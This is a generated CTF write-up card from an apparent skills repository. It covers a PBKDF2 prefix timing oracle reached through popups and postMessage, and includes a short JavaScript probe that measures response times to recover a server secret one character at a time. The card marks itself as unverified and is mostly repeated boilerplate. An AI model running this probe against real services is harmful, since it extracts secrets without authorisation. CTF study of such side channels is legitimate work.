# CTF Web - Advanced Client-Side Attacks - PBKDF2 Prefix Timing Oracle via postMessage (UNbreakable 2026)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D51022C3410EC939`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side-advanced.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#pbkdf2-prefix-timing-oracle-via-postmessage-unbreakable-2026
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(svfgp): Server checks secret.startsWith(candidate) where verification involves expensive PBKDF2 (3M iterations). Mismatches return fast; matches run the full KDF, creating a measurable timing difference.

## Concept

Apply the documented PBKDF2 Prefix Timing Oracle via postMessage (UNbreakable 2026) technique when a challenge shows the same pattern.

## Objective

Apply the documented PBKDF2 Prefix Timing Oracle via postMessage (UNbreakable 2026) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed.

## Indicators

- (svfgp): Server checks secret.startsWith(candidate) where verification involves expensive PBKDF2 (3M iterations). Mismatches return fast; matches run the full KDF, creating a measu
- PBKDF2 Prefix Timing Oracle via postMessage (UNbreakable 2026)

## Phases

### analysis: Recognize PBKDF2 Prefix Timing Oracle via postMessage (UNbreakable 2026)

(svfgp): Server checks secret.startsWith(candidate) where verification involves expensive PBKDF2 (3M iterations). Mismatches return fast; matches run the full KDF, creating a measurable timing difference.

### exploitation: PBKDF2 Prefix Timing Oracle via postMessage (UNbreakable 2026)

Apply the documented pbkdf2 prefix timing oracle via postmessage (unbreakable 2026) technique with challenge-specific parameters and inspect the result.

```javascript
async function probeChar(known, candidates) {
  const timings = {};
  for (const c of candidates) {
    const start = performance.now();
    // Navigate popup to verification endpoint with candidate prefix
    popup.location = `${TARGET}/verify?prefix=${known}${c}`;
    await waitForResponse();  // postMessage or load event
    timings[c] = performance.now() - start;
  }
  return Object.entries(timings).sort((a, b) => b[1] - a[1])[0][0];
}
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side-advanced.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#pbkdf2-prefix-timing-oracle-via-postmessage-unbreakable-2026

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
